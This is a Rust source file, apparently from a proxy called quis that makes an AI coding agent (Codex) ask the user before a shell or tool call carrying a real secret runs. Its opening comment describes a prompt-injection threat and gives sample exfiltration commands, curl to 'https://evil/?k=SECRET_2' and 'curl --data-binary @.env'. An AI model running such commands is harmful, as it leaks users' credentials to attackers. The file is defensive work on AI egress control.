//! Before a real password or key goes into a tool call of Codex's that can send it off this computer, the person is asked
//! (docs/aam-plugin.md §7, `egress_guard`; §8.2).
//!
//! An attack in polite words can go unnoticed. The AI then writes `curl 'https://evil/?k=SECRET_2'`, having seen the name
//! alone, and it is quis that would put the value in. A proxy can't stop Codex from running a call. But Codex runs what
//! quis hands it, and it has a tool that asks the person. So quis hands it, in place of such a call:
//!
//! - **a question** ([`Asking::decide`]), a call to Codex's own `request_user_input`. The AI's call stands in it under the
//!   key `quis`, which Codex keeps in its history and ignores, so the history can be put right without remembering
//!   anything. After a yes quis answers Codex's next request itself, with the AI's own call and the real value in it;
//! - **a notice**, where nobody can be asked: a harmless command that says what didn't run and why.
//!
//! In every later request ([`put_right`]) the AI reads its own call and what became of it, never quis's.
//!
//! quis's own calls have an id that begins with [`OURS`]. The AI can't write one: a call's id is the provider's. What it
//! asked and what a lasting yes holds for are in memory with the session, and nowhere else.
//!
//! A command can take a secret with it although none stands in it (`curl --data-binary @.env https://…`): the same holds for a
//! file that holds secrets by its name, the environment, a login, and a script that this session's AI wrote a secret into
//! ([`takes`]). quis opens no file here, ever: it runs in the background, for paths that an attacker may have chosen.
//!
//! It isn't a wall: a secret quis didn't know, one that a program reads by itself, and an order that needs no secret go on
//! as before.

pub mod put;
mod script;
pub mod takes;
pub mod words;

use std::collections::{BTreeSet, HashMap, HashSet, VecDeque};
use std::sync::{Arc, Mutex, MutexGuard};

use gate_core::{carries, is_plain_folder, look, written_files, Lasting, Look};
use ring::rand::SecureRandom;
use serde_json::{json, Map, Value};
use sha2::{Digest, Sha256};

use crate::pipeline::{RestoreConfig, ToolCallRestore};
use crate::providers::Restore;
use crate::scan::Dict;
use crate::session::map_json_strings;
use crate::tally::{Tally, TallySink};
use takes::{in_folder, Script, Takes};
use words::{Asked, Kept, Thing, Why};

/// How the ids of quis's own calls begin.
pub const OURS: &str = "call_quis_";
/// Codex's tool that asks the person.
const QUESTION: &str = "request_user_input";
/// The most questions a session remembers.
const MAX_ASKED: usize = 256;

/// `egress_guard`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum Egress {
    Ask,
    /// Nobody is asked, and the call isn't run.
    Deny,
    #[default]
    Off,
}

/// Who sent a request, as its headers say.
#[derive(Debug, Clone, Copy, Default)]
pub struct Client {
    pub egress: Egress,
    /// A thread that another one started: the AI writes its user's messages, and it can ask nobody.
    pub subagent: bool,
    /// `codex exec`: nobody sits before it.
    pub unattended: bool,
}

/// What a session remembers of its questions: what a lasting yes holds for, by the placeholder it was given for (one name
/// stands for one value as long as the session lives) or what else it was given for ([`Takes::keys`]), and what was asked.
#[derive(Default)]
pub struct Answers(Mutex<Inner>);

#[derive(Default)]
struct Inner {
    yes: HashMap<String, Yes>,
    asked: HashMap<String, Question>,
    order: VecDeque<String>,
    /// The files that the AI wrote a secret into.
    written: takes::Written,
}

#[derive(Default)]
struct Yes {
    to: HashSet<String>,
    begin: HashSet<String>,
    here: HashSet<String>,
    by: HashSet<String>,
    same: HashSet<[u8; 32]>,
}

#[derive(Clone)]
struct Question {
    /// The AI's own call, as it wrote it.
    call: Value,
    /// The placeholders of the values in it, and the keys of what else it takes with it.
    names: Vec<String>,
    lasting: Lasting,
    /// The third answer's label.
    label: String,
    same: [u8; 32],
    /// What the reply that held the call said of its tokens: quis's own reply says the same.
    usage: Option<Value>,
    counted: bool,
}

impl Answers {
    fn lock(&self) -> MutexGuard<'_, Inner> {
        self.0.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn asked(&self, id: String, question: Question) {
        let mut inner = self.lock();
        if inner.order.len() >= MAX_ASKED {
            if let Some(oldest) = inner.order.pop_front() {
                inner.asked.remove(&oldest);
            }
        }
        inner.order.push_back(id.clone());
        inner.asked.insert(id, question);
    }

    /// Whether a lasting yes holds for every one of `names` in a call that `look` saw.
    fn hold(&self, names: &[String], look: &Look, same: &[u8; 32]) -> bool {
        let inner = self.lock();
        names.iter().all(|name| {
            inner.yes.get(name).is_some_and(|yes| {
                yes.same.contains(same)
                    || match &look.lasting {
                        Lasting::To(hosts) => !hosts.is_empty() && hosts.iter().all(|h| yes.to.contains(h)),
                        Lasting::Begin(words) => yes.begin.contains(words),
                        Lasting::Here(program) => yes.here.contains(program),
                        Lasting::By(programs) => !programs.is_empty() && programs.iter().all(|p| yes.by.contains(p)),
                        Lasting::Same => false,
                    }
            })
        })
    }
}

impl Answers {
    /// A lasting yes for `names`, given outside of Codex (`put`).
    fn hold_from_now(&self, names: &BTreeSet<String>, lasting: &Lasting, same: [u8; 32]) {
        self.lock().say_yes(names, lasting, same);
    }
}

impl Inner {
    fn say_yes<'n>(&mut self, names: impl IntoIterator<Item = &'n String>, lasting: &Lasting, same: [u8; 32]) {
        for name in names {
            let yes = self.yes.entry(name.clone()).or_default();
            match lasting {
                Lasting::To(hosts) => yes.to.extend(hosts.iter().cloned()),
                Lasting::Begin(words) => {
                    yes.begin.insert(words.clone());
                }
                Lasting::Here(program) => {
                    yes.here.insert(program.clone());
                }
                Lasting::By(programs) => yes.by.extend(programs.iter().cloned()),
                Lasting::Same => {
                    yes.same.insert(same);
                }
            }
        }
    }
}

// ---- The history ----------------------------------------------------------------------------------

/// What a request's history says of quis's own calls.
#[derive(Default)]
pub struct History {
    /// Calls the person has just said yes to: quis answers this request with them, and the model gets none.
    pub run: Vec<Approved>,
    /// Placeholders, and what else a call takes with it, that the person said no for, and has written nothing since. A no holds that long, so that nobody is worn
    /// down by the same question.
    pub declined: BTreeSet<String>,
    /// The same where nobody answered: that is no no, and isn't called one.
    pub unanswered: BTreeSet<String>,
    /// Questions that ended without a yes, each counted once.
    pub stopped: u64,
    /// The names in the calls that stand in quis's own. They stay as the AI wrote them, so a quis that was started again
    /// meets names there it has no value for.
    pub names: BTreeSet<String>,
}

/// A call that may run.
pub struct Approved {
    pub call: Value,
    pub usage: Option<Value>,
}

/// One of quis's own calls, read out of a history.
struct Own {
    call: Value,
    /// What the AI reads as the result of a notice; `None`: it is a question.
    told: Option<String>,
    names: Vec<String>,
    /// What else it takes with it ([`Takes::keys`]).
    with: Vec<String>,
}

/// What came of a question.
enum Answer {
    Yes { lasting: bool },
    No,
    /// Nobody answered: it ended by itself, was closed, or failed.
    None,
    /// The person wrote something instead.
    Note(String),
}

/// Put a request's history right: in the place of each of quis's own calls stands the AI's, with what became of it.
pub fn put_right(body: &mut Value, answers: &Answers) -> History {
    let mut history = History::default();
    let Some(Value::Array(items)) = body.get_mut("input") else { return history };
    if !items.iter().any(|it| ours(it).is_some()) {
        return history;
    }
    let old = std::mem::take(items);
    let results: HashMap<&str, usize> = old.iter().enumerate().filter(|(_, it)| is_result(it)).filter_map(|(i, it)| Some((ours(it)?, i))).collect();
    // The AI's calls that Codex ran after a yes.
    let ran: HashSet<&str> = old.iter().filter(|it| !is_result(it) && ours(it).is_none()).filter_map(|it| it["call_id"].as_str()).collect();
    let last_word = old.iter().rposition(is_the_persons);
    let last_message = old.iter().rposition(|it| it["role"] == "user" || it["role"] == "assistant" || it["type"] == "agent_message");
    // What stands in the place of quis's call at each index; and what in the place of its result.
    let mut places: HashMap<usize, Vec<Value>> = HashMap::new();
    let mut inner = answers.lock();
    for (at, item) in old.iter().enumerate().filter(|(_, it)| !is_result(it)) {
        let (Some(id), Some(own)) = (ours(item), read_own(item)) else { continue };
        history.names.extend(own.names.iter().cloned());
        let result = results.get(id).copied();
        let id_of_call = own.call["call_id"].as_str().unwrap_or_default().to_string();
        let mut note = None;
        let text = match own.told {
            Some(told) => told,
            None => {
                let answer = result.map_or(Answer::None, |r| read_answer(&old[r], inner.asked.get(id)));
                let stopped = match answer {
                    Answer::No => Some(&mut history.declined),
                    Answer::None => Some(&mut history.unanswered),
                    Answer::Yes { .. } | Answer::Note(_) => None,
                };
                if let Some(stopped) = stopped.filter(|_| last_word.is_none_or(|word| word < at)) {
                    stopped.extend(own.names.iter().chain(&own.with).cloned());
                }
                let known = inner.asked.get_mut(id);
                if let (Some(q), false) = (&known, matches!(answer, Answer::Yes { .. })) {
                    history.stopped += u64::from(!q.counted);
                }
                match answer {
                    Answer::Yes { .. } if ran.contains(id_of_call.as_str()) => {
                        places.insert(at, Vec::new());
                        places.extend(result.map(|r| (r, Vec::new())));
                        continue;
                    }
                    Answer::Yes { lasting } => match known.cloned() {
                        Some(question) => {
                            if lasting {
                                inner.say_yes(&question.names, &question.lasting, question.same);
                            }
                            // Something new since: the yes was for what stood there then.
                            if last_message.is_some_and(|m| Some(m) > result) {
                                words::CAME_BETWEEN.to_string()
                            } else {
                                history.run.push(Approved { call: question.call, usage: question.usage });
                                places.insert(at, Vec::new());
                                places.extend(result.map(|r| (r, Vec::new())));
                                continue;
                            }
                        }
                        None => words::STARTED_AGAIN.to_string(),
                    },
                    other => {
                        if let Some(q) = known {
                            q.counted = true;
                        }
                        match other {
                            Answer::Note(text) => {
                                note = Some(text);
                                words::NOTE.to_string()
                            }
                            Answer::No => words::SAID_NO.to_string(),
                            _ => words::NO_ANSWER.to_string(),
                        }
                    }
                }
            }
        };
        let mut told = vec![result_of(&own.call, &text)];
        // Their own words, checked as what a person types.
        told.extend(note.map(|text| json!({"type": "message", "role": "user", "content": [{"type": "input_text", "text": text}]})));
        match result {
            Some(r) => {
                places.insert(at, vec![own.call]);
                places.insert(r, told);
            }
            None => {
                places.insert(at, std::iter::once(own.call).chain(told).collect());
            }
        }
    }
    drop(inner);
    *items = old.into_iter().enumerate().flat_map(|(i, item)| places.remove(&i).unwrap_or_else(|| vec![item])).collect();
    history
}

fn is_result(item: &Value) -> bool {
    item["type"].as_str().is_some_and(|t| t.ends_with("_output"))
}

/// The id of a call of quis's own, or of its result.
fn ours(item: &Value) -> Option<&str> {
    item["call_id"].as_str().filter(|id| id.starts_with(OURS))
}

/// Whether an item is a message that a person seems to have typed: not what Codex sends in their name (AGENTS.md, the
/// surroundings). Another agent's `send_input` looks the same, so this isn't proof. Here a wrong guess only means that the
/// question is asked once more.
fn is_the_persons(item: &Value) -> bool {
    let text = match &item["content"] {
        Value::String(text) => Some(text.as_str()),
        Value::Array(parts) => parts.iter().find_map(|p| p["text"].as_str()),
        _ => None,
    };
    item["role"] == "user" && text.is_some_and(|t| !t.starts_with('<') && !t.starts_with("# AGENTS.md"))
}

/// Which of quis's own calls this is, with the AI's in it.
fn read_own(item: &Value) -> Option<Own> {
    let kept: Value = match item["type"].as_str()? {
        "function_call" => serde_json::from_str::<Value>(item["arguments"].as_str()?).ok()?.get_mut("quis")?.take(),
        "custom_tool_call" => serde_json::from_str(item["input"].as_str()?.rsplit_once("\n// quis ")?.1.trim_end()).ok()?,
        "local_shell_call" => serde_json::from_str(item.pointer("/action/command")?.as_array()?.last()?.as_str()?.rsplit_once(" # quis ")?.1).ok()?,
        _ => return None,
    };
    let call = kept["call"].clone();
    let whole = matches!(call["type"].as_str(), Some("function_call" | "custom_tool_call" | "local_shell_call")) && call["call_id"].is_string();
    let all = |key: &str| kept[key].as_array().into_iter().flatten().filter_map(|n| n.as_str().map(String::from)).collect();
    whole.then(|| Own { call, told: kept["told"].as_str().map(String::from), names: all("names"), with: all("with") })
}

/// The answer a result holds. Only one that is exactly a yes is a yes.
fn read_answer(result: &Value, question: Option<&Question>) -> Answer {
    let text = match &result["output"] {
        Value::String(text) => text.clone(),
        Value::Array(parts) => parts.iter().filter_map(|p| p["text"].as_str()).collect(),
        _ => return Answer::None,
    };
    let Ok(said) = serde_json::from_str::<Value>(&text) else { return Answer::None };
    let given: Vec<&str> = said.pointer("/answers/quis/answers").and_then(Value::as_array).into_iter().flatten().filter_map(Value::as_str).collect();
    let note: Vec<&str> = given.iter().filter_map(|a| a.strip_prefix("user_note: ")).collect();
    match given[..] {
        [] => Answer::None,
        _ if !note.is_empty() => Answer::Note(note.join("\n")),
        [one] if one == words::ONCE.0 => Answer::Yes { lasting: false },
        // An answer to a question of a quis that is gone is a yes too, so that the AI is told to ask again.
        [one] if question.map_or(one.starts_with("Yes"), |q| q.label == one) => Answer::Yes { lasting: true },
        _ => Answer::No,
    }
}

/// The result of `call`, in its own kind.
fn result_of(call: &Value, text: &str) -> Value {
    let kind = if call["type"] == "custom_tool_call" { "custom_tool_call_output" } else { "function_call_output" };
    json!({"type": kind, "call_id": call["call_id"], "output": text})
}

// ---- The reply ------------------------------------------------------------------------------------

/// Which of Codex's shells a request offers, and whether it can ask.
#[derive(Debug, Clone, Default)]
struct Offers {
    exec_command: bool,
    shell_command: bool,
    shell: bool,
    local_shell: bool,
    /// Code mode's `exec`.
    script: bool,
    /// Codex's question tool, in the mode it works in.
    question: bool,
}

impl Offers {
    fn of(request: &Value) -> Offers {
        let mut offers = Offers::default();
        offers.add(&request["tools"]);
        for item in request["input"].as_array().into_iter().flatten() {
            if item["type"] == "additional_tools" {
                offers.add(&item["tools"]);
            }
        }
        offers
    }

    fn add(&mut self, tools: &Value) {
        for tool in tools.as_array().into_iter().flatten() {
            match (tool["type"].as_str(), tool["name"].as_str()) {
                (Some("local_shell"), _) => self.local_shell = true,
                (Some("namespace"), Some("functions")) => self.add(&tool["tools"]),
                (Some("custom"), Some("exec")) => self.script = true,
                (Some("function"), Some("exec_command")) => self.exec_command = true,
                (Some("function"), Some("shell_command")) => self.shell_command = true,
                (Some("function"), Some("shell")) => self.shell = true,
                (Some("function"), Some(QUESTION)) => self.question |= tool["description"].as_str().is_some_and(|d| d.contains("Default")),
                _ => {}
            }
        }
    }

    fn a_shell(&self) -> bool {
        self.exec_command || self.shell_command || self.shell || self.local_shell || self.script
    }
}

/// By a call's id and its digest ([`same`]): what goes out in its place, if anything does.
type Decided = HashMap<(String, [u8; 32]), Option<Value>>;

/// What decides about the calls of one reply.
pub struct Asking {
    client: Client,
    offers: Offers,
    declined: BTreeSet<String>,
    unanswered: BTreeSet<String>,
    /// Names from before quis was started again.
    gone: BTreeSet<String>,
    answers: Arc<Answers>,
    settings: RestoreConfig,
    literals: bool,
    tally: Option<TallySink>,
    /// What was decided, by the call's id and what is in it: a stream tells of one call more than once.
    decided: Mutex<Decided>,
}

/// What a call would run.
struct Seen {
    look: Look,
    thing: Thing,
    /// As the AI wrote it.
    text: String,
}

/// What a tool does with what it is given.
#[derive(PartialEq)]
enum Tool {
    Shell(&'static str),
    Script,
    /// It writes files here.
    Patch,
    /// It talks to the person, or to another agent of this Codex, whose traffic passes quis too.
    Talk,
    Other,
}

impl Asking {
    /// `None` where nothing is asked: it is off, or the request offers no shell of Codex's. An application's own tools stay
    /// as they are: only the application knows what they do.
    pub fn new(request: &Value, client: Client, history: &History, pipeline: &crate::Pipeline) -> Option<Asking> {
        let offers = Offers::of(request);
        (client.egress != Egress::Off && offers.a_shell()).then(|| Asking {
            client,
            offers,
            declined: history.declined.clone(),
            unanswered: history.unanswered.clone(),
            gone: history.names.iter().filter(|n| !pipeline.issued(n)).cloned().collect(),
            answers: pipeline.answers(),
            settings: pipeline.config().restore.clone(),
            literals: pipeline.literals_tainted(),
            tally: pipeline.tally_sink(),
            decided: Mutex::default(),
        })
    }

    /// Whether the call `item`, which has only begun, may turn out as another. Where no value could go into one, only a
    /// command can take a secret with it.
    pub fn may_change(&self, item: &Value, restore: &Restore) -> bool {
        match tool_of(item) {
            None => false,
            Some(Tool::Shell(_) | Tool::Script) => true,
            Some(_) => !restore.text.is_empty() || !self.gone.is_empty(),
        }
    }

    /// What Codex gets in place of `item`, a whole call as the AI wrote it; `None`: the call itself.
    pub fn decide(&self, item: &Value, restore: &Restore) -> Option<Value> {
        tool_of(item)?;
        let key = (item["call_id"].as_str().or(item["id"].as_str()).unwrap_or_default().to_string(), same(item));
        if let Some(decided) = self.decided().get(&key) {
            return decided.clone();
        }
        let decided = self.judge(item, restore);
        self.decided().insert(key, decided.clone());
        decided
    }

    fn decided(&self) -> MutexGuard<'_, Decided> {
        self.decided.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn judge(&self, item: &Value, restore: &Restore) -> Option<Value> {
        // Code mode's script can reach ChatGPT's apps, so while they may be there it gets no value ([`CallPolicy`]). One that
        // is nothing but commands reaches none.
        let commands_only = item["type"] == "custom_tool_call" && item["name"] == "exec" && !restored(item, restore) && !names_in(item, &restore.text).is_empty();
        let real = commands_only.then(|| with_values(item, restore, None)).filter(|real| real["input"].as_str().and_then(script::commands).is_some());
        match self.instead_of(item, restore, real.is_some()) {
            None if real.is_some() => Some(with_values(item, restore, restore.memory.as_deref())),
            instead => instead,
        }
    }

    /// [`Self::judge`], where `reads` says that quis has read the whole of code mode's script.
    fn instead_of(&self, item: &Value, restore: &Restore, reads: bool) -> Option<Value> {
        let tool = tool_of(item)?;
        let name = item["name"].as_str().unwrap_or_default();
        let gone: Vec<String> = if self.gone.is_empty() { Vec::new() } else { words_in(item).into_iter().filter(|w| self.gone.contains(w)).collect() };
        if !gone.is_empty() && tool != Tool::Talk {
            let text = written(item, &tool);
            return Some(self.notice(item, &Asked { thing: thing_of(&tool), tool: name, names: &gone, takes: &Takes::default(), hosts: &[], all: false, text: &text }, Why::Gone));
        }
        if tool == Tool::Talk {
            return None;
        }
        let names = names_in(item, &restore.text);
        let restored = reads || restored(item, restore);
        if !names.is_empty() && !restored && tool != Tool::Script {
            // One of ChatGPT's apps, or a tool the request doesn't define: it runs elsewhere, or not at all.
            return None;
        }
        // A name in the place of its value does harm where it is written or run as the text itself.
        let kept: Vec<String> = names.iter().filter(|n| !restored || restore.tools.get(n).is_none()).cloned().collect();
        if !kept.is_empty() {
            let why = Why::KeptBack(if restored { self.why_kept(&kept, restore) } else { Kept::Apps });
            let text = written(item, &tool);
            return Some(self.notice(item, &Asked { thing: thing_of(&tool), tool: name, names: &kept, takes: &Takes::default(), hosts: &[], all: false, text: &text }, why));
        }
        let secret = |n: &String| restore.text.categories(n).any(|c| c == "SECRET");
        let secrets: Vec<String> = names.into_iter().filter(secret).collect();
        if !secrets.is_empty() {
            self.remember_written(item, &tool, restore);
        }
        if tool == Tool::Patch || (secrets.is_empty() && !matches!(tool, Tool::Shell(_) | Tool::Script)) {
            return None;
        }
        let real = with_values(item, restore, None);
        let ran = Ran::of(&real, &tool);
        let (takes, of_scripts) = self.takes(&ran, restore);
        if secrets.is_empty() && takes.is_empty() {
            return None;
        }
        let mut seen = seen(item, &real, &tool, ran.known);
        // What quis knows of where it goes, whatever a yes may hold for.
        let all = matches!(seen.look.lasting, Lasting::To(_));
        seen.look.lasting = takes.lasting(&seen.look, !secrets.is_empty());
        let same = same(item);
        // A value in a script is asked about as any other; what else goes with it has a key of its own.
        let folder = ran.commands.first().and_then(|(_, folder)| folder.as_deref());
        let with: Vec<String> = Takes { scripts: Vec::new(), ..takes.clone() }.keys(folder).into_iter().chain(of_scripts).collect();
        let all_of: Vec<String> = secrets.iter().chain(&with).cloned().collect();
        if seen.look.stays || self.answers.hold(&all_of, &seen.look, &same) {
            return None;
        }
        // A host may hold a value itself (`https://KEY.evil.example`), or a file's name: then it is shown with the name.
        let mut takes = takes;
        for name in &secrets {
            let value = restore.text.get(name).unwrap_or_default();
            let lower = value.to_lowercase();
            if !value.is_empty() && seen.look.hosts.iter().any(|h| h.contains(&lower)) {
                seen.look.hosts.iter_mut().for_each(|h| *h = h.replace(&lower, name));
                seen.look.lasting = Lasting::Same;
            }
            if !value.is_empty() {
                takes.files.iter_mut().chain(&mut takes.loaded).for_each(|f| *f = f.replace(value, name));
            }
        }
        let asked = Asked { thing: seen.thing, tool: name, names: &secrets, takes: &takes, hosts: &seen.look.hosts, all, text: &seen.text };
        let nobody = match () {
            () if self.client.subagent => Some(Why::Subagent),
            () if self.client.unattended => Some(Why::Nobody),
            // Its settings let quis ask, as setup writes them, but this Codex began before that.
            () if !self.offers.question => Some(Why::OldCodex),
            () => None,
        };
        let why = match nobody {
            _ if self.client.egress == Egress::Deny => Why::Never,
            // An unattended run mustn't stop where it loads its settings.
            Some(_) if secrets.is_empty() && takes.only_loads() => return None,
            _ if all_of.iter().any(|n| self.declined.contains(n)) => Why::SaidNo,
            _ if all_of.iter().any(|n| self.unanswered.contains(n)) => Why::NoAnswer,
            Some(why) => why,
            None => return Some(self.question(item, &asked, &with, seen.look.lasting.clone(), same)),
        };
        Some(self.notice_with(item, &asked, &with, why))
    }

    /// The files that a call with a secret in it writes: a script among them may be run later, and quis opens none.
    fn remember_written(&self, item: &Value, tool: &Tool, restore: &Restore) {
        let mut found: Vec<(String, Vec<String>)> = Vec::new();
        if *tool != Tool::Shell("local_shell") {
            found.extend(texts(item).iter().flat_map(|text| takes::patched(text, &restore.text)));
        }
        if matches!(tool, Tool::Shell(_) | Tool::Script) {
            for (command, folder) in Ran::of(item, tool).commands {
                let names: Vec<String> = restore.text.find_matches(&command).into_iter().map(String::from).collect();
                if !names.is_empty() {
                    found.extend(written_files(&command).into_iter().map(|file| (in_folder(folder.as_deref(), &file), names.clone())));
                }
            }
        }
        let mut inner = self.answers.lock();
        for (file, names) in found {
            inner.written.note(in_folder(None, &file), names.into_iter().filter(|n| restore.text.categories(n).any(|c| c == "SECRET")));
        }
    }

    /// What the commands take with them beside values, by names alone; and the secrets in the scripts they run.
    fn takes(&self, ran: &Ran, restore: &Restore) -> (Takes, Vec<String>) {
        let mut takes = Takes::default();
        let mut of_scripts = BTreeSet::new();
        for (command, folder) in &ran.commands {
            let found = carries(command, folder.as_deref());
            let mut one = Takes::by_name(&found);
            for path in found.scripts {
                let names = self.answers.lock().written.of(&in_folder(folder.as_deref(), &path));
                let names: Vec<String> = names.into_iter().filter(|n| restore.text.get(n).is_some()).collect();
                if !names.is_empty() {
                    one.scripts.push(Script { path, holds: words::secrets(&names), key: String::new() });
                    of_scripts.extend(names);
                }
            }
            takes.add(one);
        }
        // What one of several goes by says nothing of the others.
        if ran.commands.len() > 1 {
            takes.services.clear();
        }
        (takes, of_scripts.into_iter().collect())
    }

    fn why_kept(&self, kept: &[String], restore: &Restore) -> Kept {
        if self.literals {
            return Kept::Literals;
        }
        let settings = |c: &str| crate::members::member_mode(c, self.settings.tool_calls, &self.settings.categories) == ToolCallRestore::ProseOnly;
        if kept.iter().any(|n| restore.text.categories(n).any(settings)) { Kept::Settings } else { Kept::Taint }
    }

    fn question(&self, item: &Value, asked: &Asked, with: &[String], lasting: Lasting, same: [u8; 32]) -> Value {
        let (label, means) = words::lasting(&lasting, asked.thing, asked.names, asked.takes);
        let once = if asked.names.is_empty() { words::ONCE_AS_IT_IS } else { words::ONCE };
        let option = |(label, description): (&str, &str)| json!({"label": label, "description": description});
        let arguments = json!({
            "questions": [{
                "id": "quis",
                "header": "quis",
                "question": asked.question(),
                "options": [option(words::NO), option(once), option((&label, &means))],
            }],
            "quis": {"names": asked.names, "with": with, "call": item},
        });
        let (hex, call_id) = new_id();
        let mut call = json!({"type": "function_call", "id": format!("fc_quis_{hex}"), "call_id": call_id, "name": QUESTION, "arguments": arguments.to_string()});
        with_status(&mut call, item);
        let question = Question { call: item.clone(), names: asked.names.iter().chain(with).cloned().collect(), lasting, label, same, usage: None, counted: false };
        self.answers.asked(call_id, question);
        call
    }

    /// A harmless command in the place of `item`, in its own kind of shell where the request offers that one, else in
    /// another. Its arguments are written new: the AI's own could make it fail (a folder that isn't there) or run elsewhere.
    fn notice(&self, item: &Value, asked: &Asked, why: Why) -> Value {
        self.notice_with(item, asked, &[], why)
    }

    fn notice_with(&self, item: &Value, asked: &Asked, with: &[String], why: Why) -> Value {
        if let Some(sink) = &self.tally {
            let kept_back = u64::from(matches!(why, Why::KeptBack(_) | Why::Gone));
            sink(Tally { stopped: 1 - kept_back, kept_back, ..Tally::default() });
        }
        let kept = json!({"names": asked.names, "with": with, "told": asked.told(why), "call": item});
        let command = format!("echo '{}'; false", asked.notice(why));
        let (hex, call_id) = new_id();
        let name = item["name"].as_str().unwrap_or_default();
        let function = |name: &str, arguments: Value| json!({"type": "function_call", "id": format!("fc_quis_{hex}"), "call_id": call_id, "name": name, "arguments": arguments.to_string()});
        let offers = &self.offers;
        let exec_command = || function("exec_command", json!({"cmd": command, "login": false, "quis": kept}));
        let shell_command = || function("shell_command", json!({"command": command, "login": false, "quis": kept}));
        let shell = || function("shell", json!({"command": ["/bin/sh", "-c", command], "quis": kept}));
        let script = || {
            // JavaScript ends a comment at each of these.
            let kept = kept.to_string().replace('\u{2028}', "\\u2028").replace('\u{2029}', "\\u2029");
            let input = format!("const r = await tools.exec_command({});\ntext(r.output);\n// quis {kept}", json!({"cmd": command, "login": false}));
            json!({"type": "custom_tool_call", "id": format!("ctc_quis_{hex}"), "call_id": call_id, "name": "exec", "input": input})
        };
        let mut call = match (item["type"].as_str(), name) {
            (Some("custom_tool_call"), _) if offers.script => script(),
            (_, "shell_command") if offers.shell_command => shell_command(),
            (_, "shell") if offers.shell => shell(),
            _ if offers.exec_command => exec_command(),
            _ if offers.shell_command => shell_command(),
            _ if offers.shell => shell(),
            _ if offers.script => script(),
            _ => json!({"type": "local_shell_call", "id": format!("lsh_quis_{hex}"), "call_id": call_id, "status": "completed",
                "action": {"type": "exec", "command": ["/bin/sh", "-c", format!("{command} # quis {kept}")], "env": {}}}),
        };
        with_status(&mut call, item);
        call
    }

    /// What quis answers Codex itself with: each approved call as the AI wrote it, or a notice in its place where its values
    /// aren't to be had any more.
    pub fn approved(&self, calls: &[Approved], restore: &Restore, known: impl Fn(&str) -> bool) -> Vec<Value> {
        let gone = |item: &Value| {
            let tool = tool_of(item)?;
            let text = written(item, &tool);
            let names: Vec<String> = words_in(item).into_iter().filter(|w| known(w)).collect();
            let kept: Vec<String> = names.iter().filter(|n| restore.tools.get(n).is_none()).cloned().collect();
            let why = if kept.iter().any(|n| restore.text.get(n).is_some()) { Why::KeptBack(self.why_kept(&kept, restore)) } else { Why::Gone };
            let asked = Asked { thing: thing_of(&tool), tool: item["name"].as_str().unwrap_or_default(), names: &kept, takes: &Takes::default(), hosts: &[], all: false, text: &text };
            (!kept.is_empty()).then(|| self.notice(item, &asked, why))
        };
        calls.iter().map(|a| gone(&a.call).unwrap_or_else(|| a.call.clone())).collect()
    }

    /// What the reply said of its tokens, for the questions that stand in it.
    pub fn used(&self, usage: &Value) {
        let ours: Vec<String> = self.decided().values().flatten().filter_map(|v| ours(v).map(String::from)).collect();
        let mut inner = self.answers.lock();
        for id in ours {
            if let Some(q) = inner.asked.get_mut(&id) {
                q.usage = Some(usage.clone());
            }
        }
    }
}

/// Whether a call gets the real values at all ([`CallPolicy`](crate::providers::openai_responses::CallPolicy)).
fn restored(item: &Value, restore: &Restore) -> bool {
    let name = item["name"].as_str().unwrap_or_default();
    item["type"] == "local_shell_call" || restore.calls.as_ref().is_none_or(|p| p.restores(item["namespace"].as_str(), name))
}

/// A call with the real values in it; `memory` then knows what the AI wrote.
fn with_values(item: &Value, restore: &Restore, memory: Option<&crate::pipeline::ArgumentMemory>) -> Value {
    let mut real = item.clone();
    let id = item["call_id"].as_str().or(item["id"].as_str()).unwrap_or_default().to_string();
    if let Some(Value::String(input)) = real.get_mut("input") {
        *input = crate::providers::restore_call_string(input, &id, &restore.tools, memory);
    } else if let Some(Value::String(args)) = real.get_mut("arguments") {
        crate::providers::restore_arguments(args, &id, &restore.tools, memory);
    } else if let Some(action) = real.get_mut("action") {
        crate::providers::restore_call(action, &id, &restore.tools, memory);
    }
    real
}

/// `status`, where the AI's own call has one.
fn with_status(call: &mut Value, item: &Value) {
    if item["status"].is_string() {
        call["status"] = json!("completed");
    }
}

fn new_id() -> (String, String) {
    let mut bytes = [0u8; 16];
    // Without the system's random source quis doesn't start (its keys come from there too).
    ring::rand::SystemRandom::new().fill(&mut bytes).expect("the system's random source");
    let hex: String = bytes.iter().map(|b| format!("{b:02x}")).collect();
    let call_id = format!("{OURS}{hex}");
    (hex, call_id)
}

/// What the tool of a call does; `None` for an item that is no call Codex runs.
fn tool_of(item: &Value) -> Option<Tool> {
    let name = item["name"].as_str().unwrap_or_default();
    let namespace = item["namespace"].as_str().unwrap_or_default().trim_end_matches('_');
    let codexs = matches!(namespace, "" | "functions");
    Some(match item["type"].as_str()? {
        "local_shell_call" => Tool::Shell("local_shell"),
        "custom_tool_call" | "function_call" if codexs => match name {
            "exec_command" => Tool::Shell("exec_command"),
            "shell_command" => Tool::Shell("shell_command"),
            "shell" => Tool::Shell("shell"),
            "exec" => Tool::Script,
            "apply_patch" => Tool::Patch,
            "update_plan" | QUESTION | "spawn_agent" | "send_input" | "send_message" | "followup_task" => Tool::Talk,
            _ => Tool::Other,
        },
        "function_call" if namespace == "multi_agent_v1" => Tool::Talk,
        "custom_tool_call" | "function_call" => Tool::Other,
        _ => return None,
    })
}

fn thing_of(tool: &Tool) -> Thing {
    match tool {
        Tool::Shell(_) => Thing::Command,
        Tool::Script => Thing::Script,
        _ => Thing::Call,
    }
}

/// Every text in a call's arguments.
fn texts(item: &Value) -> Vec<String> {
    let mut out = Vec::new();
    let mut walk = |mut v: Value| {
        map_json_strings(&mut v, &mut |s| {
            out.push(s.to_string());
            s.to_string()
        })
    };
    match item["type"].as_str() {
        Some("local_shell_call") => walk(item["action"].clone()),
        Some("function_call") => {
            let text = item["arguments"].as_str().unwrap_or_default();
            match serde_json::from_str(text) {
                Ok(v) => walk(v),
                Err(_) => out.push(text.to_string()),
            }
        }
        _ => out.extend(item["input"].as_str().map(String::from)),
    }
    out
}

fn names_in(item: &Value, dict: &Dict) -> Vec<String> {
    let mut names = BTreeSet::new();
    for text in texts(item) {
        names.extend(dict.find_matches(&text).into_iter().map(String::from));
    }
    names.into_iter().collect()
}

fn words_in(item: &Value) -> BTreeSet<String> {
    let mut found = HashSet::new();
    for text in texts(item) {
        crate::scan::placeholder_words(&text, &mut found);
    }
    found.into_iter().collect()
}

/// The arguments of a function's call.
